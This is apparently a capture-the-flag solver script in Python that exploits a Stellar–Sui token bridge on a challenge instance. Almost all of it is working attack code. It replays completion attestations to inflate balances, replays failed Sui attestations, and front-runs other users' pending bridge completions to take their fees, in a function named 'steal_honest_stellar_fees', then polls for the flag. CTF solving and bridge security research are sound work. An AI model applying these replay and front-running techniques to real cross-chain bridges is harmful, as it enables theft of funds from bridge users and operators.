#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path
from typing import Any


BASE = os.environ.get("OUTERSTELLAR_BASE", "https://outer-stellar-c3bdb59e81d9.instancer.sekai.team").rstrip("/")
ATTEMPT = Path(__file__).resolve().parent
WORK = ATTEMPT / "live-work"
TOOLS = Path(os.environ.get("OUTERSTELLAR_TOOLS", str(ATTEMPT / "tools-linux-amd64")))
STELLAR = TOOLS / "stellar"
SUI = TOOLS / "sui"
GAS = "100000000"
TARGET = 250


class CommandError(RuntimeError):
    def __init__(self, cmd: list[str], rc: int, out: str, err: str):
        super().__init__(f"command failed rc={rc}: {' '.join(cmd)}\nstdout={out[-2000:]}\nstderr={err[-2000:]}")
        self.cmd = cmd
        self.rc = rc
        self.out = out
        self.err = err


def log(msg: str) -> None:
    print(f"[outerstellar] {msg}", flush=True)


def run(cmd: list[str], *, input_text: str | None = None, timeout: int = 120, retries: int = 1) -> str:
    last: CommandError | None = None
    for attempt in range(retries):
        proc = subprocess.run(
            cmd,
            input=input_text,
            text=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            timeout=timeout,
        )
        if proc.returncode == 0:
            return proc.stdout.strip()
        last = CommandError(cmd, proc.returncode, proc.stdout, proc.stderr)
        low = (proc.stdout + proc.stderr).lower()
        if not any(
            s in low
            for s in (
                "connection refused",
                "unavailable",
                "timed out",
                "timeout",
                "checkpoint",
                "low-level protocol error",
                "status code: 502",
                "status code: 503",
                "status code: 504",
            )
        ):
            break
        time.sleep(2 + attempt)
    assert last is not None
    raise last


def run_ok(cmd: list[str], **kw: Any) -> tuple[bool, str]:
    try:
        return True, run(cmd, **kw)
    except Exception as exc:
        return False, str(exc)


def http_json(path: str, *, method: str = "GET", body: Any = None, timeout: int = 30, retries: int = 20) -> Any:
    url = path if path.startswith("http") else BASE + path
    data = None if body is None else json.dumps(body).encode()
    headers = {"Accept": "application/json", "Content-Type": "application/json", "User-Agent": "outerstellar-solver/1.0"}
    last: Exception | None = None
    for attempt in range(retries):
        try:
            req = urllib.request.Request(url, data=data, headers=headers, method=method)
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                return json.loads(resp.read().decode())
        except urllib.error.HTTPError as exc:
            last = exc
            try:
                payload = exc.read().decode(errors="replace")
                if payload:
                    obj = json.loads(payload)
                    if exc.code in (202, 403, 404, 409, 500):
                        return obj
            except Exception:
                pass
        except Exception as exc:
            last = exc
        time.sleep(min(5, 1 + attempt // 3))
    raise RuntimeError(f"HTTP {method} {url} failed: {last}")


def rpc_json(url: str, method: str, params: list[Any] | None = None, retries: int = 12) -> Any:
    payload = {"jsonrpc": "2.0", "id": 1, "method": method, "params": params or []}
    data = json.dumps(payload).encode()
    headers = {"Accept": "application/json", "Content-Type": "application/json", "User-Agent": "outerstellar-solver/1.0"}
    last: Exception | None = None
    for attempt in range(retries):
        try:
            req = urllib.request.Request(url, data=data, headers=headers, method="POST")
            with urllib.request.urlopen(req, timeout=20) as resp:
                obj = json.loads(resp.read().decode())
            if "error" in obj:
                raise RuntimeError(obj["error"])
            return obj["result"]
        except Exception as exc:
            last = exc
            time.sleep(min(5, 1 + attempt // 2))
    raise RuntimeError(f"RPC {method} failed: {last}")


def ensure_tools() -> None:
    TOOLS.mkdir(parents=True, exist_ok=True)
    if not STELLAR.exists():
        log("downloading Stellar CLI")
        run(
            [
                "bash",
                "-lc",
                f"set -euo pipefail; cd {TOOLS}; "
                "curl -fsSL https://github.com/stellar/stellar-cli/releases/download/v26.0.0/"
                "stellar-cli-26.0.0-x86_64-unknown-linux-gnu.tar.gz | tar -xz stellar",
            ],
            timeout=180,
        )
    if not SUI.exists():
        log("downloading Sui CLI")
        run(
            [
                "bash",
                "-lc",
                f"set -euo pipefail; cd {TOOLS}; "
                "curl -fsSL https://github.com/MystenLabs/sui/releases/download/mainnet-v1.72.2/"
                "sui-mainnet-v1.72.2-ubuntu-x86_64.tgz | tar -xz --strip-components=1 ./sui",
            ],
            timeout=300,
        )
    STELLAR.chmod(0o755)
    SUI.chmod(0o755)


def wait_info() -> dict[str, Any]:
    info = http_json("/info", retries=20)
    if not info.get("running"):
        http_json("/", retries=1)
    for _ in range(80):
        info = http_json("/info", retries=1)
        if info.get("running") and info.get("bridge"):
            (ATTEMPT / "live_info.json").write_text(json.dumps(info, indent=2))
            return info
        log(f"waiting for integrated instance: {info.get('message') or info}")
        time.sleep(5)
    raise TimeoutError("instance did not become ready")


def write_sui_config(
    client_config: Path,
    keystore: Path,
    rpc_url: str,
    active_address: str,
    basic_auth: str | None = None,
) -> None:
    basic_auth_value = f"\"{basic_auth}\"" if basic_auth else "~"
    client_config.write_text(
        "\n".join(
            [
                "---",
                "keystore:",
                f"  File: {keystore}",
                "envs:",
                "  - alias: local",
                f"    rpc: \"{rpc_url}\"",
                "    ws: ~",
                f"    basic_auth: {basic_auth_value}",
                "active_env: local",
                f"active_address: \"{active_address}\"",
                "",
            ]
        )
    )


def setup_configs(info: dict[str, Any]) -> dict[str, str]:
    WORK.mkdir(parents=True, exist_ok=True)
    stellar = info["node_info"]["stellar"]
    sui = info["node_info"]["sui"]
    stellar_cfg = WORK / "stellar"
    stellar_cfg.mkdir(exist_ok=True)
    sui_cfg = WORK / "sui-client.yaml"
    sui_keystore = WORK / "sui.keystore"
    sui_home = WORK / "sui-home"
    if sui_keystore.exists():
        sui_keystore.unlink()
    aliases = sui_keystore.with_name("sui.aliases")
    if aliases.exists():
        aliases.unlink()
    if sui_home.exists():
        shutil.rmtree(sui_home)

    ok, out = run_ok(
        [str(STELLAR), "keys", "add", "player", "--secret-key", "--overwrite", "--config-dir", str(stellar_cfg)],
        input_text=stellar["player_secret"] + "\n",
        timeout=60,
    )
    if not ok:
        log(f"stellar key import warning: {out[-300:]}")

    write_sui_config(
        sui_cfg,
        sui_keystore,
        BASE + "/",
        sui["player_address"],
        f"outerstellar:{sui['uuid']}",
    )
    sui_home_config = sui_home / ".sui" / "sui_config"
    sui_home_config.mkdir(parents=True, exist_ok=True)
    (sui_home_config / "client.yaml").write_text(sui_cfg.read_text())
    os.environ["HOME"] = str(sui_home)
    ok, out = run_ok(
        [
            str(SUI),
            "keytool",
            "--keystore-path",
            str(sui_keystore),
            "--json",
            "import",
            sui["player_secret"],
            "ed25519",
            "--alias",
            "player",
        ],
        timeout=60,
    )
    if not ok and "already exists" not in out.lower() and "duplicate" not in out.lower():
        raise RuntimeError(out)

    return {
        "stellar_cfg": str(stellar_cfg),
        "sui_cfg": str(sui_cfg),
        "sui_keystore": str(sui_keystore),
        "sui_home": str(sui_home),
        "stellar_rpc": BASE + stellar["endpoint"],
        "sui_rpc": BASE + sui["endpoint"],
    }


def stellar_base(env: dict[str, str], info: dict[str, Any], *, source: str = "player") -> list[str]:
    return [
        str(STELLAR),
        "contract",
        "invoke",
        "--config-dir",
        env["stellar_cfg"],
        "--network-passphrase",
        info["node_info"]["stellar"]["network_passphrase"],
        "--rpc-url",
        env["stellar_rpc"],
        "--source-account",
        source,
        "--instruction-leeway",
        "10000000",
        "--id",
        info["bridge"]["stellar_contract_id"],
        "--",
    ]


def stellar_balance(env: dict[str, str], info: dict[str, Any]) -> int:
    player = info["node_info"]["stellar"]["player_public"]
    out = run(
        [
            str(STELLAR),
            "contract",
            "invoke",
            "--config-dir",
            env["stellar_cfg"],
            "--network-passphrase",
            info["node_info"]["stellar"]["network_passphrase"],
            "--rpc-url",
            env["stellar_rpc"],
            "--source-account",
            "player",
            "--id",
            info["bridge"]["stellar_contract_id"],
            "--send",
            "no",
            "--",
            "balance",
            "--owner",
            player,
        ],
        timeout=120,
        retries=6,
    )
    return int(out.strip().strip('"'))


def create_stellar_trustline(env: dict[str, str], info: dict[str, Any]) -> None:
    issuer = info["node_info"]["stellar"]["sekai_issuer"]
    cmd = [
        str(STELLAR),
        "tx",
        "new",
        "change-trust",
        "--config-dir",
        env["stellar_cfg"],
        "--network-passphrase",
        info["node_info"]["stellar"]["network_passphrase"],
        "--rpc-url",
        env["stellar_rpc"],
        "--source-account",
        "player",
        "--line",
        f"SEKAI:{issuer}",
    ]
    ok, out = run_ok(cmd, timeout=120, retries=4)
    if not ok and "op_line_full" not in out.lower() and "already" not in out.lower():
        raise RuntimeError(out)
    log("stellar trustline ready")


def stellar_claim(env: dict[str, str], info: dict[str, Any]) -> None:
    player = info["node_info"]["stellar"]["player_public"]
    ok, out = run_ok(stellar_base(env, info) + ["claim", "--claimant", player], timeout=120, retries=3)
    if ok:
        log("stellar claim executed")
    elif "AlreadyClaimed" in out or "#8" in out:
        log("stellar claim was already used")
    else:
        raise RuntimeError(out)


def byte_vec(data: bytes | str) -> list[int]:
    if isinstance(data, str):
        if data.startswith("0x"):
            data = bytes.fromhex(data[2:])
        else:
            data = data.encode()
    return [int(b) for b in data]


def sui_sign(env: dict[str, str], info: dict[str, Any], tx_bytes: str) -> str:
    addr = "player"
    old_home = os.environ.get("HOME")
    os.environ["HOME"] = env["sui_home"]
    try:
        out = run(
            [
                str(SUI),
                "keytool",
                "--keystore-path",
                env["sui_keystore"],
                "--json",
                "sign",
                "--address",
                addr,
                "--data",
                tx_bytes,
            ],
            timeout=60,
        )
    finally:
        if old_home is None:
            os.environ.pop("HOME", None)
        else:
            os.environ["HOME"] = old_home
    data = json.loads(out)
    for key in ("suiSignature", "signature", "signatureBase64"):
        value = data.get(key)
        if isinstance(value, str):
            return value
    raise RuntimeError(f"could not find signature in keytool output: {data}")


def sui_execute_tx(env: dict[str, str], info: dict[str, Any], tx_bytes: str) -> dict[str, Any]:
    sig = sui_sign(env, info, tx_bytes)
    result = rpc_json(
        env["sui_rpc"],
        "sui_executeTransactionBlock",
        [
            tx_bytes,
            [sig],
            {"showEffects": True, "showObjectChanges": True, "showEvents": True},
            "WaitForLocalExecution",
        ],
        retries=10,
    )
    status = result.get("effects", {}).get("status", {})
    if isinstance(status, dict) and status.get("status") not in (None, "success"):
        raise RuntimeError(f"Sui transaction failed: {status}")
    return result


def sui_build_move_call(env: dict[str, str], info: dict[str, Any], function: str, args: list[Any]) -> str:
    bridge = info["bridge"]
    sender = info["node_info"]["sui"]["player_address"]
    built = rpc_json(
        env["sui_rpc"],
        "unsafe_moveCall",
        [
            sender,
            bridge["sui_package_id"],
            "bridge",
            function,
            [],
            args,
            None,
            GAS,
        ],
        retries=10,
    )
    return built["txBytes"]


def sui_call(env: dict[str, str], info: dict[str, Any], function: str, args: list[Any], *, timeout: int = 180) -> dict[str, Any]:
    _ = timeout
    tx_bytes = sui_build_move_call(env, info, function, args)
    return sui_execute_tx(env, info, tx_bytes)


def sui_split_coin(env: dict[str, str], info: dict[str, Any], coin_id: str, amounts: list[int]) -> dict[str, Any]:
    sender = info["node_info"]["sui"]["player_address"]
    built = rpc_json(
        env["sui_rpc"],
        "unsafe_splitCoin",
        [
            sender,
            coin_id,
            [str(x) for x in amounts],
            None,
            GAS,
        ],
        retries=10,
    )
    return sui_execute_tx(env, info, built["txBytes"])


def sui_coin_type(info: dict[str, Any]) -> str:
    return f"{info['bridge']['sui_package_id']}::sekai::SEKAI"


def sui_sekai_coins(env: dict[str, str], info: dict[str, Any]) -> list[dict[str, Any]]:
    addr = info["node_info"]["sui"]["player_address"]
    coins: list[dict[str, Any]] = []
    cursor = None
    while True:
        res = rpc_json(env["sui_rpc"], "suix_getCoins", [addr, sui_coin_type(info), cursor, 100])
        coins.extend(res.get("data", []))
        if not res.get("hasNextPage"):
            return coins
        cursor = res.get("nextCursor")


def wait_sui_sekai_total(env: dict[str, str], info: dict[str, Any], minimum: int, timeout: int = 120) -> list[dict[str, Any]]:
    deadline = time.time() + timeout
    last: list[dict[str, Any]] = []
    while time.time() < deadline:
        last = sui_sekai_coins(env, info)
        total = sum(int(c["balance"]) for c in last)
        if total >= minimum:
            return last
        time.sleep(2)
    raise RuntimeError(f"Sui SEKAI total below {minimum}: {last}")


def sui_claim(env: dict[str, str], info: dict[str, Any]) -> None:
    try:
        sui_call(env, info, "claim", [info["bridge"]["sui_bridge_object_id"]])
        log("sui claim executed")
        return
    except Exception as exc:
        out = str(exc)
    if "EAlreadyClaimed" in out or "MoveAbort" in out and "8" in out:
        log("sui claim was already used")
    else:
        raise RuntimeError(out)


def split_reserves(env: dict[str, str], info: dict[str, Any], reserve_count: int = 10) -> None:
    if reserve_count <= 0:
        return
    coins = sui_sekai_coins(env, info)
    total = sum(int(c["balance"]) for c in coins)
    one_count = sum(1 for c in coins if int(c["balance"]) == 1)
    if one_count >= reserve_count:
        return
    if total < 100:
        log(f"skip reserve split on resume: Sui SEKAI total={total}, one-token reserves={one_count}")
        return
    largest = max(coins, key=lambda c: int(c["balance"]))
    if int(largest["balance"]) <= reserve_count:
        return
    log(f"splitting {reserve_count} one-token reserve coins from {largest['coinObjectId']}")
    sui_split_coin(env, info, largest["coinObjectId"], [1] * reserve_count)
    time.sleep(3)


def deposit_sui_coin_to_stellar(env: dict[str, str], info: dict[str, Any], coin_id: str, label: str) -> bool:
    player_stellar = info["node_info"]["stellar"]["player_public"]
    log(f"depositing Sui coin {coin_id} to Stellar ({label})")
    try:
        sui_call(
            env,
            info,
            "deposit_to_stellar",
            [info["bridge"]["sui_bridge_object_id"], coin_id, byte_vec(player_stellar)],
        )
        return True
    except Exception as exc:
        out = str(exc)
    log(f"deposit failed for {coin_id}: {out[-500:]}")
    return False


def stellar_pending(info: dict[str, Any]) -> list[dict[str, Any]]:
    uuid = info["node_info"]["stellar"]["uuid"]
    obj = http_json(f"/stellar/{uuid}/pending_transactions", retries=3)
    return obj.get("pending_transactions", []) if obj.get("ok") else []


def stellar_attestations(info: dict[str, Any]) -> list[dict[str, Any]]:
    uuid = info["node_info"]["stellar"]["uuid"]
    obj = http_json(f"/stellar/{uuid}/attestations", retries=3)
    return obj.get("attestations", []) if obj.get("ok") else []


def sui_attestations(info: dict[str, Any]) -> list[dict[str, Any]]:
    uuid = info["node_info"]["sui"]["uuid"]
    obj = http_json(f"/sui/{uuid}/attestations", retries=3)
    return obj.get("attestations", []) if obj.get("ok") else []


def normalize_completion(tx: dict[str, Any]) -> dict[str, Any]:
    return {
        "recipient": tx["recipient"],
        "amount": int(tx["amount"]),
        "message_id": tx["message_id"],
        "attestation": tx["attestation"],
        "status": tx.get("status"),
        "event_id": tx.get("event_id") or tx.get("id"),
    }


def player_stellar_completions(info: dict[str, Any]) -> list[dict[str, Any]]:
    player = info["node_info"]["stellar"]["player_public"]
    rows = [*stellar_pending(info), *stellar_attestations(info)]
    out: dict[str, dict[str, Any]] = {}
    for row in rows:
        if row.get("recipient") == player and row.get("attestation") and row.get("message_id"):
            out[row["message_id"]] = normalize_completion(row)
    return list(out.values())


def replay_stellar_completion(env: dict[str, str], info: dict[str, Any], tx: dict[str, Any], fee_recipient: str) -> tuple[bool, str]:
    tx = normalize_completion(tx)
    cmd = stellar_base(env, info) + [
        "complete_from_sui",
        "--recipient",
        tx["recipient"],
        "--amount",
        str(tx["amount"]),
        "--message_id",
        tx["message_id"].removeprefix("0x"),
        "--attestation",
        tx["attestation"],
        "--fee_recipient",
        fee_recipient,
    ]
    return run_ok(cmd, timeout=120, retries=3)


def wait_for_player_completion(info: dict[str, Any], min_amount: int, timeout: int = 120) -> dict[str, Any]:
    deadline = time.time() + timeout
    while time.time() < deadline:
        rows = player_stellar_completions(info)
        if rows:
            best = max(rows, key=lambda r: int(r["amount"]))
            if int(best["amount"]) >= min_amount:
                return best
        time.sleep(1)
    raise TimeoutError("no player Stellar completion attestation appeared")


def complete_all_player_stellar(env: dict[str, str], info: dict[str, Any]) -> None:
    player = info["node_info"]["stellar"]["player_public"]
    seen: set[str] = set()
    for _ in range(40):
        rows = player_stellar_completions(info)
        progress = False
        for tx in sorted(rows, key=lambda r: -int(r["amount"])):
            mid = tx["message_id"]
            if mid in seen:
                continue
            ok, out = replay_stellar_completion(env, info, tx, player)
            seen.add(mid)
            if ok:
                log(f"completed player Stellar release amount={tx['amount']} mid={mid[:12]}")
                progress = True
                time.sleep(1)
            elif "MessageAlreadyProcessed" not in out and "#7" not in out:
                log(f"player completion failed amount={tx['amount']}: {out[-400:]}")
        if not progress:
            break


def steal_honest_stellar_fees(env: dict[str, str], info: dict[str, Any], seen: set[str]) -> None:
    player = info["node_info"]["stellar"]["player_public"]
    for tx in stellar_pending(info):
        if tx.get("recipient") == player:
            continue
        mid = tx.get("message_id")
        if not mid or mid in seen or not tx.get("attestation"):
            continue
        seen.add(mid)
        fee = int(tx.get("amount", 0)) // 8
        ok, out = replay_stellar_completion(env, info, tx, player)
        if ok:
            log(f"front-ran honest Stellar completion amount={tx.get('amount')} fee={fee} mid={mid[:12]}")
        elif "MessageAlreadyProcessed" not in out and "#7" not in out:
            log(f"honest fee front-run failed mid={mid[:12]}: {out[-400:]}")


def complete_failed_sui_attestation(env: dict[str, str], info: dict[str, Any], used: set[str]) -> bool:
    player_sui = info["node_info"]["sui"]["player_address"]
    for att in sui_attestations(info):
        if att.get("function") != "complete_from_stellar":
            continue
        if att.get("status") != "failed":
            continue
        mid = att.get("message_id")
        if not mid or mid in used:
            continue
        used.add(mid)
        fee = int(att["amount"]) // 8
        if fee <= 0:
            log(f"skip failed Sui completion amount={att['amount']} fee=0 mid={mid[:12]}")
            continue
        log(f"replaying failed Sui completion amount={att['amount']} fee={fee} mid={mid[:12]}")
        try:
            sui_call(
                env,
                info,
                "complete_from_stellar",
                [
                    info["bridge"]["sui_bridge_object_id"],
                    att["recipient"],
                    str(int(att["amount"])),
                    byte_vec(mid),
                    byte_vec("0x" + att["attestation"]),
                    player_sui,
                ],
                timeout=180,
            )
            log("failed Sui attestation replayed; player should own the Sui-side fee")
            return True
        except Exception as exc:
            out = str(exc)
        log(f"Sui failed-attestation replay failed: {out[-500:]}")
    return False


def drain_player_sui_to_stellar(
    env: dict[str, str],
    info: dict[str, Any],
    *,
    wait_seconds: int = 30,
    honest_seen: set[str] | None = None,
) -> None:
    deadline = time.time() + wait_seconds
    coins: list[dict[str, Any]] = []
    while time.time() < deadline:
        if honest_seen is not None:
            steal_honest_stellar_fees(env, info, honest_seen)
        coins = [c for c in sui_sekai_coins(env, info) if int(c["balance"]) > 0]
        if coins:
            break
        time.sleep(2)
    if not coins:
        return
    for coin in sorted(coins, key=lambda c: int(c["balance"])):
        deposit_sui_coin_to_stellar(env, info, coin["coinObjectId"], f"drain balance={coin['balance']}")
        time.sleep(2)
    deadline = time.time() + 90
    done: set[str] = set()
    player = info["node_info"]["stellar"]["player_public"]
    while time.time() < deadline:
        if honest_seen is not None:
            steal_honest_stellar_fees(env, info, honest_seen)
        for tx in player_stellar_completions(info):
            if tx["message_id"] in done:
                continue
            ok, out = replay_stellar_completion(env, info, tx, player)
            done.add(tx["message_id"])
            if ok:
                log(f"completed drained Sui->Stellar release amount={tx['amount']}")
            elif "MessageAlreadyProcessed" not in out and "#7" not in out:
                log(f"drained completion failed: {out[-300:]}")
        time.sleep(2)


def fetch_flag() -> str | None:
    obj = http_json("/flag", retries=2)
    if obj.get("ok") and isinstance(obj.get("flag"), str):
        return obj["flag"]
    log(f"flag not available yet: {obj}")
    return None


def exploit() -> str:
    ensure_tools()
    info = wait_info()
    env = setup_configs(info)
    log(f"using {BASE}")
    log(f"player Stellar {info['node_info']['stellar']['player_public']}")
    log(f"player Sui {info['node_info']['sui']['player_address']}")

    flag = fetch_flag()
    if flag:
        return flag

    sui_claim(env, info)
    reserve_count = int(os.environ.get("OUTERSTELLAR_RESERVES", "0"))
    split_reserves(env, info, reserve_count)

    if not player_stellar_completions(info):
        try:
            wait_sui_sekai_total(env, info, 50, timeout=90)
        except Exception as exc:
            log(f"claim coin wait warning: {exc}")

    coins = sui_sekai_coins(env, info)
    big = max(coins, key=lambda c: int(c["balance"])) if coins else None
    if big is not None and int(big["balance"]) >= 50:
        initial_amount = int(big["balance"])
        deposit_sui_coin_to_stellar(env, info, big["coinObjectId"], f"initial balance={initial_amount}")
    else:
        initial_amount = 90
        log("no large Sui coin found; continuing with existing attestations")

    first = wait_for_player_completion(info, min_amount=max(1, min(initial_amount, 50)), timeout=150)
    log(f"got player completion amount={first['amount']} mid={first['message_id'][:12]}; inflating Stellar release buffer")
    player_stellar = info["node_info"]["stellar"]["player_public"]
    for i in range(4):
        ok, out = replay_stellar_completion(env, info, first, player_stellar)
        log(f"pre-trustline buffer replay {i + 1}: {'ok' if ok else out[-160:]}")
        time.sleep(0.5)

    honest_seen: set[str] = set()

    create_stellar_trustline(env, info)
    for _ in range(3):
        steal_honest_stellar_fees(env, info, honest_seen)
        time.sleep(0.5)
    complete_all_player_stellar(env, info)
    steal_honest_stellar_fees(env, info, honest_seen)
    stellar_claim(env, info)
    steal_honest_stellar_fees(env, info, honest_seen)

    try:
        bal = stellar_balance(env, info)
        log(f"Stellar balance after self path: {bal}")
    except Exception as exc:
        log(f"balance check warning: {exc}")

    drain_player_sui_to_stellar(env, info, wait_seconds=2, honest_seen=honest_seen)

    failed_sui_used: set[str] = set()
    reserve_cursor = 0
    reserve_last = 0.0
    deadline = time.time() + int(os.environ.get("OUTERSTELLAR_EXPLOIT_SECONDS", "520"))
    while time.time() < deadline:
        complete_all_player_stellar(env, info)
        steal_honest_stellar_fees(env, info, honest_seen)

        if complete_failed_sui_attestation(env, info, failed_sui_used):
            drain_player_sui_to_stellar(env, info, honest_seen=honest_seen)

        now = time.time()
        if reserve_count > 0 and now - reserve_last > 7:
            reserve_last = now
            coins = sorted([c for c in sui_sekai_coins(env, info) if int(c["balance"]) == 1], key=lambda c: c["coinObjectId"])
            if reserve_cursor < len(coins):
                coin = coins[reserve_cursor]
                reserve_cursor += 1
                if deposit_sui_coin_to_stellar(env, info, coin["coinObjectId"], "reserve checkpoint trigger"):
                    time.sleep(2)
                    complete_all_player_stellar(env, info)

        try:
            bal = stellar_balance(env, info)
            log(f"current Stellar balance: {bal}")
            if bal >= TARGET:
                flag = fetch_flag()
                if flag:
                    return flag
        except Exception as exc:
            log(f"balance poll warning: {exc}")
        time.sleep(2)

    flag = fetch_flag()
    if flag:
        return flag
    raise TimeoutError("exploit loop ended before flag endpoint opened")


def main() -> None:
    flag = exploit()
    (ATTEMPT / "flag.txt").write_text(flag + "\n")
    print(f"FLAG: {flag}", flush=True)
    nonce = os.environ.get("VERIFY_NONCE")
    if nonce:
        print(f"VERIFY-{nonce}", flush=True)


if __name__ == "__main__":
    main()
